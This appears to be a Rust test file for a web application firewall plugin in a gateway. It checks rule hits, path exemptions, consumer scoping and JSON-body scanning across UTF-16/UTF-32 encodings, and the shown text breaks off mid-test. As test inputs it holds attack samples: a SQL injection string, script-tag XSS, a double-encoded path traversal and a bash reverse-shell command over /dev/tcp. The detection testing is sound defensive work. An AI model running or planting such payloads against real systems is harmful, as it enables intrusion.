use ferrum_edge::_test_support::clone_log_metadata;
use ferrum_edge::plugins::waf::Waf;
use ferrum_edge::plugins::{
    Plugin, PluginFailurePolicy, PluginResult, RequestContext, ResponseTrailerPolicy,
    plugin_failure_policy,
};
use ferrum_edge::startup::render_startup_error;
use serde_json::json;
use std::collections::HashMap;

fn ctx(method: &str, path: &str) -> RequestContext {
    RequestContext::new("203.0.113.10".into(), method.into(), path.into())
}

/// A mapped gateway Consumer with the given username.
fn consumer_named(username: &str) -> ferrum_edge::config::types::Consumer {
    let mut consumer = super::plugin_utils::create_test_consumer();
    consumer.username = username.to_string();
    consumer
}

/// Build a WAF for the rule-semantics tests in this file.
///
/// Pins `scan_budget_ms: 0` (unbounded) unless the config sets its own budget.
/// The production default is a 50 ms wall-clock budget, which since issue #5528
/// never skips the scan — so a recorded hit no longer depends on machine speed.
/// A CLEAN body scanned by a starved runner (an oversubscribed machine,
/// parallel test threads beside busy neighbours) still picks up
/// `waf.scan_timed_out=true`, and under the opt-in
/// `on_scan_timeout: fail_closed` would turn an expected `Continue` into
/// `Reject`, so a test of rule behaviour would really be asserting machine
/// speed. The budget and `on_scan_timeout` paths are covered on their own terms
/// by the `scan_budget_*` / `scan_timeout_*` tests in `src/plugins/waf/mod.rs`,
/// the issue #5528 section at the end of this file, and the `scan_timeout_*`
/// tests in the WebSocket message tests; the construction-admission tests below
/// call `Waf::new` directly so they exercise exactly the config they describe.
fn waf(mut config: serde_json::Value) -> Result<Waf, String> {
    pin_unbounded_scan_budget(&mut config);
    Waf::new(&config)
}

/// [`waf`] for the multi-instance scoring tests that need a stable config id.
fn waf_with_config_id(
    mut config: serde_json::Value,
    config_id: Option<&str>,
) -> Result<Waf, String> {
    pin_unbounded_scan_budget(&mut config);
    Waf::new_with_config_id(&config, config_id)
}

fn pin_unbounded_scan_budget(config: &mut serde_json::Value) {
    if let Some(object) = config.as_object_mut()
        && !object.contains_key("scan_budget_ms")
    {
        object.insert("scan_budget_ms".to_string(), json!(0));
    }
}

fn recommended_enforcing_waf() -> Waf {
    waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "paranoia_level": 1
    }))
    .unwrap()
}

fn encode_utf16(text: &str, big_endian: bool) -> Vec<u8> {
    let mut encoded = Vec::with_capacity(text.len().saturating_mul(2));
    for unit in text.encode_utf16() {
        let bytes = if big_endian {
            unit.to_be_bytes()
        } else {
            unit.to_le_bytes()
        };
        encoded.extend_from_slice(&bytes);
    }
    encoded
}

fn encode_utf32(text: &str, big_endian: bool) -> Vec<u8> {
    let mut encoded = Vec::with_capacity(text.len().saturating_mul(4));
    for ch in text.chars() {
        let bytes = if big_endian {
            (ch as u32).to_be_bytes()
        } else {
            (ch as u32).to_le_bytes()
        };
        encoded.extend_from_slice(&bytes);
    }
    encoded
}

const UTF32_LE_BOM: &[u8] = &[0xFF, 0xFE, 0x00, 0x00];
const UTF32_BE_BOM: &[u8] = &[0x00, 0x00, 0xFE, 0xFF];
const UTF16_LE_BOM: &[u8] = &[0xFF, 0xFE];

fn with_bom(bom: &[u8], payload: &[u8]) -> Vec<u8> {
    let mut body = Vec::with_capacity(bom.len() + payload.len());
    body.extend_from_slice(bom);
    body.extend_from_slice(payload);
    body
}

async fn scan_body_with_content_type(
    plugin: &Waf,
    content_type: &str,
    body: &[u8],
) -> (PluginResult, RequestContext) {
    let mut request = ctx("POST", "/waf");
    request
        .headers
        .insert("content-type".into(), content_type.into());
    let headers = request.headers.clone();
    let result = plugin
        .on_final_request_body_with_context(&mut request, &headers, body)
        .await;
    (result, request)
}

#[tokio::test]
async fn default_waf_monitors_sqli_query_without_blocking() {
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=%27%20OR%201%3D1".into());

    let result = plugin.authorize(&mut ctx).await;

    assert!(matches!(result, PluginResult::Continue));
    assert!(
        ctx.metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("FE-SQLI-002"))
    );
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("monitored")
    );
}

#[tokio::test]
async fn clean_waf_evaluation_records_clean_action_for_metrics() {
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=ordinary".into());

    let result = plugin.authorize(&mut ctx).await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("clean")
    );
    assert!(!ctx.metadata.contains_key("waf.rule_hits"));
}

#[tokio::test]
async fn rule_mode_can_enforce_default_rule() {
    let plugin = waf(json!({
        "rule_modes": { "FE-XSS-001": "enforce" }
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=%3Cscript%3Ealert(1)%3C/script%3E".into());

    let result = plugin.authorize(&mut ctx).await;

    match result {
        PluginResult::Reject {
            status_code, body, ..
        } => {
            assert_eq!(status_code, 403);
            assert_eq!(body, r#"{"error":"Forbidden"}"#);
        }
        other => panic!("expected reject, got {other:?}"),
    }
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("blocked")
    );
    assert_eq!(
        ctx.metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-XSS-001")
    );
}

#[tokio::test]
async fn path_exemption_short_circuits_and_writes_no_waf_metadata() {
    let plugin = waf(json!({
        "global_exemptions": { "paths": ["/health*"] },
        "rule_modes": { "FE-SQLI-002": "enforce" }
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/healthz");
    ctx.set_raw_query_string("q=%27%20OR%201%3D1".into());

    let result = plugin.authorize(&mut ctx).await;

    assert!(matches!(result, PluginResult::Continue));
    assert!(!ctx.metadata.keys().any(|key| key.starts_with("waf.")));
}

#[tokio::test]
async fn short_regex_exemption_does_not_disable_waf_on_unintended_paths() {
    // Regression for finding #7: a `~regex` exemption was matched UNANCHORED,
    // so a short pattern like `~api` exempted (and thus silently disabled the
    // entire WAF on) ANY path merely containing "api" — e.g. `/v1/api-keys`.
    // After start-anchoring, the exemption only applies to paths that BEGIN
    // with "api", so a SQLi payload on `/v1/api-keys` is still enforced.
    let plugin = waf(json!({
        "global_exemptions": { "paths": ["~api"] },
        "rule_modes": { "FE-SQLI-002": "enforce" }
    }))
    .unwrap();

    // Unintended path that merely CONTAINS "api": WAF must NOT be exempted.
    let mut unintended = ctx("GET", "/v1/api-keys");
    unintended.set_raw_query_string("q=%27%20OR%201%3D1".into());
    let result = plugin.authorize(&mut unintended).await;
    match result {
        PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
        other => panic!("expected WAF to enforce on unintended path, got {other:?}"),
    }
    assert!(
        unintended
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("FE-SQLI-002")),
        "WAF must still inspect a path that only contains the exemption substring"
    );

    // Intended path that BEGINS with the pattern: still exempt (no WAF metadata).
    let mut intended = ctx("GET", "api/v1/list");
    intended.set_raw_query_string("q=%27%20OR%201%3D1".into());
    let result = plugin.authorize(&mut intended).await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(
        !intended.metadata.keys().any(|key| key.starts_with("waf.")),
        "a path beginning with the `~regex` exemption must still short-circuit"
    );
}

#[tokio::test]
async fn regex_alternation_exemption_anchors_all_branches() {
    // Regression for finding #7 (residual): a `~regex` exemption with a
    // top-level alternation must anchor EVERY branch. Before the `^(?:...)`
    // wrap, `~health|metrics` compiled to `^health|metrics` == `(^health)|
    // (metrics)`, leaving the `metrics` branch UNANCHORED — so it exempted (and
    // silently disabled the WAF on) any path merely containing "metrics", e.g.
    // `/v1/metrics-internal`.
    let plugin = waf(json!({
        "global_exemptions": { "paths": ["~health|metrics"] },
        "rule_modes": { "FE-SQLI-002": "enforce" }
    }))
    .unwrap();

    // Path containing the second alternation branch as a substring: NOT exempt.
    let mut unintended = ctx("GET", "/v1/metrics-internal");
    unintended.set_raw_query_string("q=%27%20OR%201%3D1".into());
    let result = plugin.authorize(&mut unintended).await;
    match result {
        PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
        other => panic!(
            "expected WAF to enforce on a path merely containing an alternation branch, got {other:?}"
        ),
    }
    assert!(
        unintended
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("FE-SQLI-002")),
        "WAF must inspect a path that only contains an alternation branch substring"
    );

    // A path that BEGINS with an anchored branch is still exempt.
    let mut intended = ctx("GET", "metrics/list");
    intended.set_raw_query_string("q=%27%20OR%201%3D1".into());
    let result = plugin.authorize(&mut intended).await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(
        !intended.metadata.keys().any(|key| key.starts_with("waf.")),
        "a path beginning with an alternation branch must still short-circuit"
    );
}

#[tokio::test]
async fn waf_clears_preexisting_reserved_metadata_before_evaluation() {
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.metadata
        .insert("waf.rule_hits".to_string(), "SPOOFED".to_string());
    ctx.metadata
        .insert("waf.action".to_string(), "blocked".to_string());
    ctx.metadata
        .insert("waf.severity".to_string(), "critical".to_string());
    ctx.set_raw_query_string("q=ordinary".into());

    let result = plugin.authorize(&mut ctx).await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("clean")
    );
    assert!(!ctx.metadata.contains_key("waf.rule_hits"));
    assert!(!ctx.metadata.contains_key("waf.severity"));
}

#[tokio::test]
async fn consumer_scoped_request_rule_uses_mapped_consumer_only() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-CONSUMER-QUERY",
            "name": "consumer scoped query marker",
            "category": "custom",
            "severity": "high",
            "target": "query_values",
            "match_kind": "contains",
            "pattern": "needle",
            "conditions": { "consumers": ["alice"] },
            "action": "enforce"
        }]
    }))
    .unwrap();

    let mut anonymous_ctx = ctx("GET", "/search");
    anonymous_ctx.set_raw_query_string("q=needle".into());
    let result = plugin.authorize(&mut anonymous_ctx).await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(
        !anonymous_ctx
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("CUSTOM-CONSUMER-QUERY"))
    );

    // GHSA-rxwj-x6c6-f4j5: an unmapped external identity that spells the
    // listed Consumer username is not that Consumer.
    let mut external_ctx = ctx("GET", "/search");
    external_ctx.authenticated_identity = Some("alice".into());
    external_ctx.set_raw_query_string("q=needle".into());
    assert!(matches!(
        plugin.authorize(&mut external_ctx).await,
        PluginResult::Continue
    ));
    assert!(
        !external_ctx
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("CUSTOM-CONSUMER-QUERY"))
    );

    let mut authenticated_ctx = ctx("GET", "/search");
    authenticated_ctx.identified_consumer = Some(std::sync::Arc::new(consumer_named("alice")));
    authenticated_ctx.set_raw_query_string("q=needle".into());
    let result = plugin.authorize(&mut authenticated_ctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        authenticated_ctx
            .metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("CUSTOM-CONSUMER-QUERY")
    );
}

#[tokio::test]
async fn equals_rule_sees_the_first_semicolon_sub_pair() {
    // Issue #6579: a `;`-splitting backend receives `role=admin` from
    // `role=admin;note=ok`, so an exact-value rule must see it too.
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-ROLE-ADMIN",
            "name": "exact admin role",
            "category": "custom",
            "severity": "high",
            "target": "query_values",
            "match_kind": "equals",
            "pattern": "admin",
            "action": "enforce"
        }]
    }))
    .unwrap();
    for query in ["role=admin", "role=admin;note=ok"] {
        let mut request = ctx("GET", "/api");
        request.set_raw_query_string(query.into());
        assert!(
            matches!(
                plugin.authorize(&mut request).await,
                PluginResult::Reject { .. }
            ),
            "{query}"
        );
    }
    // `%3B` is content: the value is `admin;note=ok`, not `admin`.
    let mut encoded = ctx("GET", "/api");
    encoded.set_raw_query_string("role=admin%3Bnote%3Dok".into());
    assert!(matches!(
        plugin.authorize(&mut encoded).await,
        PluginResult::Continue
    ));
}

#[tokio::test]
async fn custom_rule_path_conditions_are_exact_unless_marked_as_prefix_or_regex() {
    let exact_plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-ADMIN-QUERY",
            "name": "admin query marker",
            "category": "custom",
            "severity": "high",
            "target": "query_values",
            "match_kind": "contains",
            "pattern": "needle",
            "conditions": { "paths": ["/admin"] },
            "action": "enforce"
        }]
    }))
    .unwrap();

    let mut suffix_ctx = ctx("GET", "/admin-public");
    suffix_ctx.set_raw_query_string("q=needle".into());
    let result = exact_plugin.authorize(&mut suffix_ctx).await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(!suffix_ctx.metadata.contains_key("waf.rule_hits"));

    let mut exact_ctx = ctx("GET", "/admin");
    exact_ctx.set_raw_query_string("q=needle".into());
    let result = exact_plugin.authorize(&mut exact_ctx).await;
    assert!(matches!(result, PluginResult::Reject { .. }));

    let prefix_plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-ADMIN-PREFIX",
            "name": "admin prefix query marker",
            "category": "custom",
            "severity": "high",
            "target": "query_values",
            "match_kind": "contains",
            "pattern": "needle",
            "conditions": { "paths": ["/admin*"] },
            "action": "enforce"
        }]
    }))
    .unwrap();

    let mut prefix_ctx = ctx("GET", "/admin-public");
    prefix_ctx.set_raw_query_string("q=needle".into());
    let result = prefix_plugin.authorize(&mut prefix_ctx).await;
    assert!(matches!(result, PluginResult::Reject { .. }));
}

#[test]
fn rule_path_conditions_must_be_canonical_policy_paths() {
    // Conditions are matched against the canonical request path, so a value
    // that cannot appear in one would leave its rule silently inactive
    // (GHSA-fcqw-793q-wg5x). Exact and `prefix*` values are held to the full
    // contract; a `~regex` is regex text and is not canonicalized.
    let with_paths = |paths: serde_json::Value| {
        json!({
            "include_default_rules": false,
            "custom_rules": [{
                "id": "CUSTOM-SCOPED",
                "name": "scoped marker",
                "category": "custom",
                "severity": "high",
                "target": "query_values",
                "match_kind": "contains",
                "pattern": "needle",
                "conditions": { "paths": paths },
                "action": "enforce"
            }]
        })
    };
    for (path, reason) in [
        ("/admin//users", "empty_segment"),
        ("//admin*", "empty_segment"),
        ("/admin/;x/y", "empty_segment"),
        ("/admin/../users", "literal_dot_segment"),
        ("/%61dmin", "percent-escapes"),
        ("/admin%2F*", "encoded_separator"),
    ] {
        let error = waf(with_paths(json!([path])))
            .err()
            .unwrap_or_else(|| panic!("{path:?} must be refused"));
        assert!(
            error.contains("conditions.paths[0]") && error.contains(reason),
            "{path:?}: {error}"
        );
    }
    for path in [
        "/admin",
        "/admin/*",
        "/admin;v=1",
        "~^/admin//x",
        "~^[^%]*$",
        "~/admin%2F.*",
        "*",
    ] {
        assert!(
            waf(with_paths(json!([path]))).is_ok(),
            "{path:?} must stay admissible"
        );
    }
}

#[tokio::test]
async fn custom_rule_regex_path_conditions_remain_unanchored() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-API-QUERY",
            "name": "api query marker",
            "category": "custom",
            "severity": "high",
            "target": "query_values",
            "match_kind": "contains",
            "pattern": "needle",
            "conditions": { "paths": ["~api"] },
            "action": "enforce"
        }]
    }))
    .unwrap();

    let mut leading_slash_ctx = ctx("GET", "/api/users");
    leading_slash_ctx.set_raw_query_string("q=needle".into());
    let result = plugin.authorize(&mut leading_slash_ctx).await;
    assert!(
        matches!(result, PluginResult::Reject { .. }),
        "operator-authored `~api` rule conditions must still match normal paths containing api"
    );

    let mut embedded_ctx = ctx("GET", "/v1/api-keys");
    embedded_ctx.set_raw_query_string("q=needle".into());
    let result = plugin.authorize(&mut embedded_ctx).await;
    assert!(
        matches!(result, PluginResult::Reject { .. }),
        "rule conditions scope protections and must preserve unanchored regex semantics"
    );
}

#[tokio::test]
async fn request_body_scan_uses_context_aware_final_body_hook() {
    let plugin = waf(json!({
        "rule_modes": { "FE-CMD-002": "enforce" }
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "application/json".into());
    assert!(plugin.requires_request_body_buffering());
    assert!(plugin.should_buffer_request_body(&ctx));

    let headers = ctx.headers.clone();
    let result = plugin
        .on_final_request_body_with_context(
            &mut ctx,
            &headers,
            br#"{"cmd":"bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"}"#,
        )
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(
        ctx.metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("FE-CMD-002"))
    );
}

#[tokio::test]
async fn body_encoding_specials_trigger_buffering_without_body_rules() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "response_inspection": true,
        "response_body_inspection": true,
        "custom_rules": [{
            "id": "FE-ENCODING-001",
            "name": "Double URL encoding",
            "category": "encoding_evasion",
            "severity": "medium",
            "target": "full_url",
            "match_kind": "contains",
            "pattern": "%25",
            "action": "enforce"
        }]
    }))
    .unwrap();

    let mut req_ctx = ctx("POST", "/submit");
    req_ctx
        .headers
        .insert("content-type".into(), "text/plain".into());
    assert!(plugin.requires_request_body_buffering());
    assert!(plugin.should_buffer_request_body(&req_ctx));
    let headers = req_ctx.headers.clone();
    let result = plugin
        .on_final_request_body_with_context(&mut req_ctx, &headers, b"file=%252e%252e%252fetc")
        .await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        req_ctx.metadata.get("waf.rule_hits").map(String::as_str),
        Some("FE-ENCODING-001")
    );

    let mut binary_req_ctx = ctx("POST", "/upload");
    binary_req_ctx
        .headers
        .insert("content-type".into(), "application/octet-stream".into());
    // Unlisted bodies are never scanned; the default
    // `on_unlisted_content_type: fail_closed` still buffers one here because
    // the enforcing encoding special makes it refusable.
    assert!(plugin.should_buffer_request_body(&binary_req_ctx));

    let mut resp_ctx = ctx("GET", "/download");
    let response_headers = HashMap::from([("content-type".to_string(), "text/plain".to_string())]);
    assert!(plugin.requires_response_body_buffering());
    assert!(plugin.should_buffer_response_body(&resp_ctx));
    let result = plugin
        .finalize_client_visible_response_body(
            &mut resp_ctx,
            200,
            &response_headers,
            b"file=%252e%252e%252fetc",
        )
        .await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        resp_ctx.metadata.get("waf.rule_hits").map(String::as_str),
        Some("FE-ENCODING-001")
    );

    let mut binary_resp_ctx = ctx("GET", "/download");
    let response_headers = HashMap::from([(
        "content-type".to_string(),
        "application/octet-stream".to_string(),
    )]);
    let result = plugin
        .finalize_client_visible_response_body(
            &mut binary_resp_ctx,
            200,
            &response_headers,
            b"file=%252e%252e%252fetc",
        )
        .await;
    // Not scanned: the enforcing special makes the unlisted response refusable
    // under the default `on_unlisted_response_content_type: fail_closed`.
    assert!(refused_as_unlisted(&result, &binary_resp_ctx));
}

#[tokio::test]
async fn highest_severity_is_preserved_across_scan_phases() {
    let plugin = waf(json!({
        "mode": "monitor",
        "include_default_rules": false,
        "custom_rules": [
            {
                "id": "CUSTOM-HIGH-QUERY",
                "name": "high query marker",
                "category": "custom",
                "severity": "high",
                "target": "query_values",
                "match_kind": "contains",
                "pattern": "high-marker",
                "action": "monitor"
            },
            {
                "id": "CUSTOM-LOW-BODY",
                "name": "low body marker",
                "category": "custom",
                "severity": "low",
                "target": "body_text",
                "match_kind": "contains",
                "pattern": "low-marker",
                "action": "monitor"
            }
        ]
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/submit");
    ctx.set_raw_query_string("q=high-marker".into());
    ctx.headers
        .insert("content-type".into(), "text/plain".into());

    assert!(matches!(
        plugin.authorize(&mut ctx).await,
        PluginResult::Continue
    ));
    assert_eq!(
        ctx.metadata.get("waf.severity").map(String::as_str),
        Some("high")
    );

    let headers = ctx.headers.clone();
    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, b"low-marker")
        .await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.severity").map(String::as_str),
        Some("high")
    );
}

#[tokio::test]
async fn custom_body_json_path_rule_scans_only_selected_value() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-JSON-1",
            "name": "message content marker",
            "category": "custom",
            "severity": "high",
            "target": { "type": "body_json_path", "path": "messages.0.content" },
            "match_kind": "contains",
            "pattern": "needle",
            "action": "enforce"
        }]
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/chat");
    ctx.headers
        .insert("content-type".into(), "application/json".into());
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(
            &mut ctx,
            &headers,
            br#"{"messages":[{"content":"needle here"}],"other":"clean"}"#,
        )
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata.get("waf.rule_hits").map(String::as_str),
        Some("CUSTOM-JSON-1")
    );
}

#[tokio::test]
async fn body_json_path_rule_scans_decoded_variants() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-JSON-DECODED",
            "name": "encoded script marker",
            "category": "custom",
            "severity": "high",
            "target": { "type": "body_json_path", "path": "comment" },
            "match_kind": "contains",
            "pattern": "<script",
            "action": "enforce"
        }]
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/chat");
    ctx.headers
        .insert("content-type".into(), "application/json".into());
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(
            &mut ctx,
            &headers,
            br#"{"comment":"&lt;script&gt;alert(1)&lt;/script&gt;"}"#,
        )
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata.get("waf.rule_hits").map(String::as_str),
        Some("CUSTOM-JSON-DECODED")
    );
}

#[tokio::test]
async fn custom_body_json_path_fp_filter_suppresses_json_ld_script() {
    // Issue #3938: per-rule fp_filters must be evaluated against the complete
    // JSON-path value after the rule matcher hits, not only the matched token.
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "ACME-1",
            "category": "custom",
            "severity": "high",
            "target": { "type": "body_json_path", "path": "user.bio" },
            "match_kind": "contains",
            "pattern": "<script",
            "action": "enforce",
            "paranoia_min": 1,
            "fp_filters": ["<script type=\"application/ld\\+json\">"],
            "conditions": { "methods": ["POST"], "paths": ["/profile*"] }
        }]
    }))
    .unwrap();

    let mut blocked = ctx("POST", "/profile/edit");
    blocked
        .headers
        .insert("content-type".into(), "application/json".into());
    let headers = blocked.headers.clone();
    let result = plugin
        .on_final_request_body_with_context(
            &mut blocked,
            &headers,
            br#"{"user":{"bio":"<script>alert(1)</script>"}}"#,
        )
        .await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        blocked.metadata.get("waf.rule_hits").map(String::as_str),
        Some("ACME-1")
    );

    let mut suppressed = ctx("POST", "/profile/edit");
    suppressed
        .headers
        .insert("content-type".into(), "application/json".into());
    let headers = suppressed.headers.clone();
    let result = plugin
        .on_final_request_body_with_context(
            &mut suppressed,
            &headers,
            br#"{"user":{"bio":"<script type=\"application/ld+json\">{\"@context\":\"https://schema.org\"}</script>"}}"#,
        )
        .await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(!suppressed.metadata.contains_key("waf.rule_hits"));
}

fn enforcing_json_path_waf(with_body_text_rule: bool) -> Waf {
    let mut rules = vec![json!({
        "id": "CUSTOM-JSON-CANARY",
        "category": "custom",
        "severity": "high",
        "target": { "type": "body_json_path", "path": "user.bio" },
        "match_kind": "contains",
        "pattern": "forbidden-canary",
        "action": "enforce"
    })];
    if with_body_text_rule {
        rules.push(json!({
            "id": "CUSTOM-TEXT-OTHER",
            "category": "custom",
            "severity": "high",
            "target": "body_text",
            "match_kind": "contains",
            "pattern": "unrelated-marker",
            "action": "enforce"
        }));
    }
    waf(json!({ "include_default_rules": false, "custom_rules": rules })).unwrap()
}

fn json_path_rule_hit(result: &PluginResult, ctx: &RequestContext) -> bool {
    matches!(result, PluginResult::Reject { .. })
        && ctx
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.split(',').any(|hit| hit == "CUSTOM-JSON-CANARY"))
}

type BodyEncoder = fn(&str) -> Vec<u8>;

#[tokio::test]
async fn body_json_path_rule_inspects_utf16_and_utf32_json_bodies() {
    let forbidden = r#"{"user":{"bio":"forbidden-canary"}}"#;
    let benign = r#"{"user":{"bio":"ordinary"}}"#;
    let cases: [(&str, &str, BodyEncoder); 25] = [
        ("utf-8", "application/json", |t| t.as_bytes().to_vec()),
        ("utf-8 bom", "application/json", |t| {
            with_bom(&[0xEF, 0xBB, 0xBF], t.as_bytes())
        }),
        (
            "utf-16le declared",
            "application/json; charset=utf-16le",
            |t| encode_utf16(t, false),
        ),
        (
            "utf-16be declared",
            "application/json; charset=utf-16be",
            |t| encode_utf16(t, true),
        ),
        ("utf-16 bare le", "application/json; charset=utf-16", |t| {
            encode_utf16(t, false)
        }),
        ("utf-16 bare be", "application/json; charset=utf-16", |t| {
            encode_utf16(t, true)
        }),
        ("utf-16le bom", "application/json", |t| {
            with_bom(UTF16_LE_BOM, &encode_utf16(t, false))
        }),
        ("utf-16le undeclared", "application/json", |t| {
            encode_utf16(t, false)
        }),
        ("utf-16be undeclared", "application/json", |t| {
            encode_utf16(t, true)
        }),
        (
            "utf-32le declared",
            "application/json; charset=utf-32le",
            |t| encode_utf32(t, false),
        ),
        (
            "utf-32be declared",
            "application/json; charset=utf-32be",
            |t| encode_utf32(t, true),
        ),
        ("utf-32le bom", "application/json", |t| {
            with_bom(UTF32_LE_BOM, &encode_utf32(t, false))
        }),
        ("utf-32be bom", "application/json", |t| {
            with_bom(UTF32_BE_BOM, &encode_utf32(t, true))
        }),
        ("utf-32le undeclared", "application/json", |t| {
            encode_utf32(t, false)
        }),
        ("utf-32be undeclared", "application/json", |t| {
            encode_utf32(t, true)
        }),
        // A misleading or unknown non-wide charset over BOMless wide text.
        (
            "utf-16le declared utf-8",
            "application/json; charset=utf-8",
            |t| encode_utf16(t, false),
        ),
        (
            "utf-16be declared utf-8",
            "application/json; charset=utf-8",
            |t| encode_utf16(t, true),
        ),
        (
            "utf-32le unknown label",
            "application/json; charset=x-unknown",
            |t| encode_utf32(t, false),
        ),
        (
            "utf-32be declared utf-8",
            "application/json; charset=utf-8",
            |t| encode_utf32(t, true),
        ),
        // A declared endianness that disagrees with the BOM: both readings
        // are inspected.
        (
            "utf-16be declared with le bom",
            "application/json; charset=utf-16be",
            |t| with_bom(UTF16_LE_BOM, &encode_utf16(t, false)),
        ),
        // A BOM of the other wide width than the declared charset: the
        // BOM-honouring reading after the mark is inspected too. (The
        // declared reading of the whole body starts with the BOM's code
        // units, so it is never a JSON document here; the body-text
        // counterpart covers that side.)
        (
            "utf-32le declared with utf-16be bom",
            "application/json; charset=utf-32le",
            |t| with_bom(&[0xFE, 0xFF], &encode_utf16(t, true)),
        ),
        (
            "utf-32be declared with utf-16le bom",
            "application/json; charset=utf-32be",
            |t| with_bom(UTF16_LE_BOM, &encode_utf16(t, false)),
        ),
        (
            "utf-32 declared with utf-16be bom",
            "application/json; charset=utf-32",
            |t| with_bom(&[0xFE, 0xFF], &encode_utf16(t, true)),
        ),
        (
            "utf-16le declared with utf-32be bom",
            "application/json; charset=utf-16le",
            |t| with_bom(UTF32_BE_BOM, &encode_utf32(t, true)),
        ),
        (
            "utf-16be declared with utf-32le bom",
            "application/json; charset=utf-16be",
            |t| with_bom(UTF32_LE_BOM, &encode_utf32(t, false)),
        ),
    ];
    for with_body_text_rule in [false, true] {
        let plugin = enforcing_json_path_waf(with_body_text_rule);
        for (label, content_type, encode) in cases {
            let (result, ctx) =
                scan_body_with_content_type(&plugin, content_type, &encode(forbidden)).await;
            assert!(
                json_path_rule_hit(&result, &ctx),
                "{label} (body_text rule: {with_body_text_rule}) must be enforced"
            );
            let (result, ctx) =
                scan_body_with_content_type(&plugin, content_type, &encode(benign)).await;
            assert!(
                matches!(result, PluginResult::Continue),
                "{label} (body_text rule: {with_body_text_rule}) benign body must pass"
            );
            assert!(!ctx.metadata.contains_key("waf.rule_hits"), "{label}");
        }
    }
}

fn container_json_path_waf(
    path: &str,
    match_kind: &str,
    pattern: &str,
    fp_filters: &[&str],
) -> Waf {
    let mut rule = json!({
        "id": "CUSTOM-JSON-CANARY",
        "category": "custom",
        "severity": "high",
        "target": { "type": "body_json_path", "path": path },
        "match_kind": match_kind,
        "pattern": pattern,
        "action": "enforce"
    });
    if !fp_filters.is_empty() {
        rule["fp_filters"] = json!(fp_filters);
    }
    waf(json!({ "include_default_rules": false, "custom_rules": [rule] })).unwrap()
}

#[tokio::test]
async fn body_json_path_rule_with_many_matching_duplicates_records_one_hit() {
    let plugin = enforcing_json_path_waf(false);
    let mut body = String::from(r#"{"user":{"#);
    for index in 0..20_000 {
        if index > 0 {
            body.push(',');
        }
        body.push_str(r#""bio":"forbidden-canary""#);
    }
    body.push_str("}}");
    let (result, ctx) =
        scan_body_with_content_type(&plugin, "application/json", body.as_bytes()).await;
    assert!(json_path_rule_hit(&result, &ctx));
    assert_eq!(
        ctx.metadata.get("waf.rule_hits").map(String::as_str),
        Some("CUSTOM-JSON-CANARY")
    );
}

#[tokio::test]
async fn body_json_path_container_rules_see_each_duplicate_reading() {
    // `equals` on a container keeps matching the last-wins reading it matched
    // before duplicates were preserved, and also matches the first-wins one.
    let plugin = container_json_path_waf("user", "equals", r#"{"bio":"forbidden-canary"}"#, &[]);
    for body in [
        br#"{"user":{"bio":"forbidden-canary"}}"#.as_slice(),
